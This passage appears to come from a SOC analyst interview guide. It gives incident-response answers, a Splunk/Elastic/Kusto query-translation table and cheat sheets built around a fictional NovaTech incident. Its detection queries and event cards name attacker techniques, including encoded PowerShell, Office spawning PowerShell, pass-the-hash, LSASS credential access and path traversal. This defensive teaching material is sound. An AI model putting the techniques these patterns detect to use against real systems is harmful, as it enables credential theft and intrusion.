156. **"You get a brute-force alert. What do you do?"** Check source IP (internal/external, TI, geo), number of failures and users targeted, **any success**, what happened after a success. Contain (block IP, lock/reset account), and fix the exposure (close RDP/SSH to the internet, MFA, keys).
157. **"A user reports a suspicious email they opened."** Find the email (sender, URLs, attachments, other recipients). Check the host for child processes of Office, network connections, dropped files, persistence. Check sign-ins for token theft. Isolate if executed, block IOCs, reset credentials, purge the email from all mailboxes.
158. **"A server is sending lots of data outbound at 2 AM."** Compare with baseline (backup job?), identify the process and destination, check TI/ownership of the destination, look for staging (archives) and prior compromise signs. Block/isolate if not explained. Escalate as a possible breach.
159. **"How would you detect pass-the-hash?"** 4624 type 3 with NTLM (`AuthenticationPackageName=NTLM`, `LogonProcessName=NtLmSsp`) for privileged accounts from workstations that don't normally use them, 4648 on the source, preceded by LSASS access (Sysmon 10). In NovaTech: admin.it NTLM type 3 from WS-ANITA.
160. **"How do you reduce false positives without missing attacks?"** Understand why the FP fires, add precise exclusions (path + signer + host, not whole hosts), add context (asset criticality, baselines), tune thresholds with data, use risk-based correlation, review exclusions regularly, measure TP/FP per rule.

---

# Part B: The Rosetta stone

The same task in every language. `—` means "no direct equivalent". The notes give the workaround.

## B1. Search and filter

| Task | Splunk SPL | ES\|QL | Kibana KQL / Lucene | Kusto KQL |
|------|-----------|--------|---------------------|-----------|
| Pick data | `index=windows sourcetype=x` | `FROM novatech-windows` | Data view | `SecurityEvent` |
| Time range | `earliest=-24h latest=now` | `WHERE @timestamp > NOW() - 24 hours` | Time picker | `where TimeGenerated > ago(24h)` |
| Equals | `EventID=4625` | `WHERE event.code == "4625"` | `event.code : 4625` | `where EventID == 4625` |
| Not equal | `EventID!=4625` | `!=` | `not event.code : 4625` | `!=` |
| Multiple values | `EventID IN (4624,4625)` | `IN ("4624","4625")` | `event.code : (4624 or 4625)` | `in (4624, 4625)` |
| AND / OR / NOT | `AND OR NOT` (AND implied) | `AND OR NOT` | `and or not` / `AND OR NOT` | `and or not()` |
| Wildcard | `user=adm*` | `LIKE "adm*"` | `user.name : adm*` | `startswith "adm"` |
| Contains | `"*admin*"` | `LIKE "*admin*"` | `*admin*` | `contains "admin"` / `has "admin"` |
| Regex | `\| regex f="..."` | `RLIKE "..."` | Lucene `/.../` | `matches regex "..."` |
| Case-insensitive | Values are case-insensitive by default | `TO_LOWER(f) == "x"` | keyword is case-sensitive | `=~`, `in~`, `has` |
| Field exists | `f=*` | `f IS NOT NULL` | `f : *` | `isnotempty(f)` |
| IP in CIDR | `cidrmatch("10.0.0.0/8",ip)` or `ip=10.0.0.0/8` | `CIDR_MATCH(ip, "10.0.0.0/8")` | `source.ip : "10.0.0.0/8"` | `ipv4_is_in_range(ip, "10.0.0.0/8")` |
| Numeric range | `bytes>1000` | `> 1000` | `bytes > 1000` / `[1000 TO *]` | `> 1000` |
| Free text | `"Failed password"` | `WHERE message LIKE "*Failed password*"` | `"Failed password"` | `where Msg has "Failed password"` |

## B2. Fields and shaping

| Task | SPL | ES\|QL | Kusto KQL |
|------|-----|--------|-----------|
| Keep columns | `table a b` / `fields a b` | `KEEP a, b` | `project a, b` |
| Drop columns | `fields - a` | `DROP a` | `project-away a` |
| Rename | `rename a AS b` | `RENAME a AS b` | `project-rename b = a` |
| New field | `eval x=a*2` | `EVAL x = a * 2` | `extend x = a * 2` |
| If/else | `if(c,a,b)`, `case(...)` | `CASE(c, a, b)` | `iff(c,a,b)`, `case(...)` |
| Null handling | `coalesce()`, `fillnull` | `COALESCE()` | `coalesce()`, `isempty()` |
| Sort | `sort - count` | `SORT count DESC` | `order by count desc` / `sort by` |
| First N | `head 10` | `LIMIT 10` | `take 10` / `top 10 by x` |
| Distinct values | `dedup a` / `stats values(a)` | `STATS BY a` | `distinct a` |
| Latest per key | `dedup user sortby -_time` | `STATS MAX(@timestamp) BY user` (then LOOKUP) | `summarize arg_max(TimeGenerated, *) by user` |

## B3. Aggregation

| Task | SPL | ES\|QL | Kusto KQL |
|------|-----|--------|-----------|
| Count by | `stats count BY src` | `STATS COUNT(*) BY source.ip` | `summarize count() by IpAddress` |
| Distinct count | `dc(user)` | `COUNT_DISTINCT(user.name)` | `dcount(TargetUserName)` |
| Conditional count | `count(eval(x="y"))` | `COUNT(*) WHERE x == "y"` (9.x) / `SUM(CASE(x == "y", 1, 0))` | `countif(x == "y")` |
| Sum/avg/min/max | `sum() avg() min() max()` | `SUM() AVG() MIN() MAX()` | `sum() avg() min() max()` |
| Percentile / median | `perc95(x)`, `median(x)` | `PERCENTILE(x, 95)`, `MEDIAN(x)` | `percentile(x, 95)` |
| Std dev | `stdev(x)` | `STD_DEV(x)` | `stdev(x)` |
| List values | `values(x)`, `list(x)` | `VALUES(x)` | `make_set(x)`, `make_list(x)` |
| Top N | `top limit=5 x` | `STATS c=COUNT(*) BY x \| SORT c DESC \| LIMIT 5` | `top 5 by count` / `summarize ... \| top 5 by c` |
| Rare | `rare x` | `... SORT c ASC` | `... order by c asc` |
| Time buckets | `bin _time span=1h` / `timechart span=1h` | `BUCKET(@timestamp, 1 hour)` | `bin(TimeGenerated, 1h)` |
| Add aggregate to each row | `eventstats avg(x) BY h` | — (STATS then LOOKUP JOIN) | `join` back, or `summarize` + `lookup` |
| Running / previous row | `streamstats`, `delta` | — | `serialize` + `prev()`, `row_cumsum()` |
| Group events into sessions | `transaction` | EQL `sequence` | `row_window_session()` / `scan` |

## B4. Strings, time, parsing

| Task | SPL | ES\|QL | Kusto KQL |
|------|-----|--------|-----------|
| Length | `len(x)` | `LENGTH(x)` | `strlen(x)` |
| Lower/upper | `lower()`, `upper()` | `TO_LOWER()`, `TO_UPPER()` | `tolower()`, `toupper()` |
| Substring | `substr(x,1,5)` | `SUBSTRING(x,1,5)` | `substring(x,0,5)` |
| Split | `split(x,".")` | `SPLIT(x,".")` | `split(x,".")` |
| Concatenate | `a." ".b` | `CONCAT(a," ",b)` | `strcat(a," ",b)` |
| Replace | `replace(x,"a","b")` | `REPLACE(x,"a","b")` | `replace_string()` / `replace_regex()` |
| Regex extract | `rex field=x "(?<ip>\d+\.\d+\.\d+\.\d+)"` | `GROK x "%{IP:ip}"` | `extract(@"(\d+\.\d+\.\d+\.\d+)",1,x)` |
| Pattern extract | `rex` | `DISSECT x "%{a} from %{ip} port %{p}"` | `parse x with * "from " ip " port " p` |
| JSON | `spath` | (mapped at ingest) | `parse_json(x).a.b` |
| URL decode | `urldecode(x)` | — (decode at ingest) | `url_decode(x)` |
| Base64 decode | — (app/`eval` add-on) | — | `base64_decode_tostring(x)` |
| Format time | `strftime(_time,"%H:%M")` | `DATE_FORMAT("HH:mm", @timestamp)` | `format_datetime(t,"HH:mm")` |
| Parse time | `strptime(s,"%Y-%m-%d")` | `DATE_PARSE("yyyy-MM-dd", s)` | `todatetime(s)` |
| Time difference | `_time - prev` | `DATE_DIFF("second", a, b)` | `datetime_diff("second", b, a)` / `b - a` |
| Hour of day | `date_hour` / `strftime(_time,"%H")` | `DATE_EXTRACT("hour_of_day", @timestamp)` | `hourofday(t)` |
| Multivalue → rows | `mvexpand x` | `MV_EXPAND x` | `mv-expand x` |

## B5. Enrichment and combining

| Task | SPL | ES\|QL / Elastic | Kusto KQL |
|------|-----|-----------------|-----------|
| CSV lookup | `lookup assets ip AS src OUTPUT owner` | `LOOKUP JOIN novatech-assets ON ip` / `ENRICH policy` | `lookup Assets on $left.src == $right.ip` / `_GetWatchlist()` |
| Read lookup | `\| inputlookup assets.csv` | `FROM novatech-assets` | `Assets` / `_GetWatchlist('x')` |
| Inner join | `join type=inner src [search ...]` | `LOOKUP JOIN` (left outer only) | `join kind=inner` |
| Anti join (not in) | `NOT [search ... \| fields src]` | `WHERE NOT ... IN (...)` | `join kind=leftanti` / `!in` |
| Stack sources | `append`, `union`, `OR` in base search | `FROM a, b` | `union a, b` |
| Subquery filter | `[search ... \| fields x]` | — (two queries) | `where x in ((T \| project x))` |
| Variables | `` `macro` `` / `eval` | — | `let` |
| GeoIP | `iplocation src` | geoip ingest processor | `geo_info_from_ip_address(ip)` |
| Sequence | `transaction` / `streamstats` | EQL `sequence by x [..] [..]` | `join` on time windows / `scan` |

## B6. Charts

| Chart | SPL | Kibana | Kusto KQL |
|-------|-----|--------|-----------|
| Line over time | `timechart span=1h count BY x` | Lens line (date histogram) / ES\|QL `STATS ... BY BUCKET()` | `summarize count() by bin(t,1h), x \| render timechart` |
| Bar | `chart count BY x` | Lens bar | `render barchart` / `columnchart` |
| Pie | `stats count BY x` → pie | Lens pie/donut | `render piechart` |
| Single value | `stats count` → single value | Lens metric | Workbook tile |
| Map | `iplocation` + `geostats` | Maps | `render` / workbook map |
| Table | `table` | Lens table / Discover | default output |

---

# Part C: One-page cheat sheets

## Splunk SPL

```spl
index=<i> sourcetype=<st> host=<h> field=value earliest=-24h        # base search: filter early
| where a>b AND like(f,"x%")            | search f=x                  # filter
| eval n=if(c,a,b), t=strftime(_time,"%F %T")                        # calculate
| rex field=_raw "from (?<src>\S+) port"                              # extract
| stats count dc(u) values(u) sum(b) avg(b) BY src                    # aggregate
| eventstats avg(x) AS avgx BY host    | streamstats current=f last(_time) AS prev BY src
| timechart span=1h count BY action    | chart count OVER host BY action
| top limit=10 src    | rare process    | dedup user    | sort - count    | head 20
| lookup assets ip AS src OUTPUT owner criticality    | inputlookup x.csv    | outputlookup y.csv
| join type=left src [search index=... | fields src x]    | append [search ...]
| table _time host src user    | fields - _raw    | rename a AS b
| tstats count WHERE index=x BY _time span=1h host
```

## Elastic ES|QL + KQL + EQL

```esql
FROM novatech-* METADATA _index
| WHERE @timestamp >= NOW() - 1 day AND event.code == "4625" AND NOT CIDR_MATCH(source.ip, "10.0.0.0/8")
| EVAL hour = DATE_TRUNC(1 hour, @timestamp), ok = CASE(event.outcome == "success", 1, 0)
| DISSECT message "%{} from %{ip} port %{port}"          | GROK message "%{IP:ip}"
| STATS fails = COUNT(*), users = COUNT_DISTINCT(user.name), list = VALUES(user.name) BY source.ip, hour
| LOOKUP JOIN novatech-threatintel ON indicator          | ENRICH policy ON field WITH x
| SORT fails DESC | KEEP source.ip, fails, users | LIMIT 20
```
```
Kibana KQL:  event.code : 4625 and not source.ip : "10.0.0.0/8" and user.name : adm*
Lucene:      event.code:4625 AND NOT source.ip:"127.0.0.1" AND process.command_line:/.*-enc.*/
EQL:         sequence by host.name with maxspan=5m
               [process where process.parent.name == "WINWORD.EXE" and process.name == "powershell.exe"]
               [network where destination.port == 443]
```

## Kusto KQL

```kql
let Start = ago(1d);
SecurityEvent
| where TimeGenerated > Start and EventID == 4625 and not(ipv4_is_private(IpAddress))
| extend Hour = bin(TimeGenerated, 1h), Domain = tostring(split(TargetAccount, @"\")[0])
| parse CommandLine with * "-enc " Encoded
| summarize Fails = count(), Users = dcount(TargetUserName), Tried = make_set(TargetUserName) by IpAddress, Hour
| join kind=leftouter (ThreatIntel | project IpAddress = indicator, threat) on IpAddress
| where Fails > 10
| project-rename SourceIP = IpAddress
| order by Fails desc
| take 20
// summarize arg_max(TimeGenerated, *) by Key | mv-expand | make_set | serialize | prev() | render timechart
```

## Event ID quick card

| Windows | Meaning | Linux / other | Meaning |
|---------|---------|---------------|---------|
| 4624 / 4625 | Logon success / fail | `Accepted` / `Failed password` | SSH success / fail |
| 4648 | Explicit credentials | `Invalid user` | Unknown username |
| 4672 | Admin logon | `sudo: ... COMMAND=` | Privileged command |
| 4688 | Process created | `useradd` / `usermod` | Account changes |
| 4698 / 7045 | Scheduled task / service | `crontab ... REPLACE` | Cron changed |
| 4720 / 4728 / 4732 | User created / added to global / local group | nginx 200 + `../` | Successful traversal |
| 4740 | Account locked | Entra 50126 / 50053 | Bad password / locked |
| 1102 | Security log cleared | Entra 0 | Sign-in success |
| Sysmon 1 / 3 / 10 / 11 / 13 / 22 | Process / network / LSASS access / file / registry / DNS | firewall deny | Blocked connection |

### Final checklist before an interview

- [ ] I can explain the architecture of Splunk, Elastic and Sentinel and how data flows from source to alert.
- [ ] I can write a brute-force, failed-then-success, and top-talkers query in all three languages without notes.
- [ ] I can explain 4624/4625 logon types, 4688, 4648, 4672, 4720/4728, 7045, 1102 and Sysmon 1/3/10/22.
- [ ] I can walk through the NovaTech incident from the phishing email to the exfiltration with times and evidence.
- [ ] I can explain a detection rule's settings (schedule, lookback, threshold, grouping, suppression, entities, MITRE).
- [ ] I can talk about tuning false positives, and give one concrete example.
- [ ] I know where my lab skills stop, and I can say "I haven't used that in production, but here's how it works."

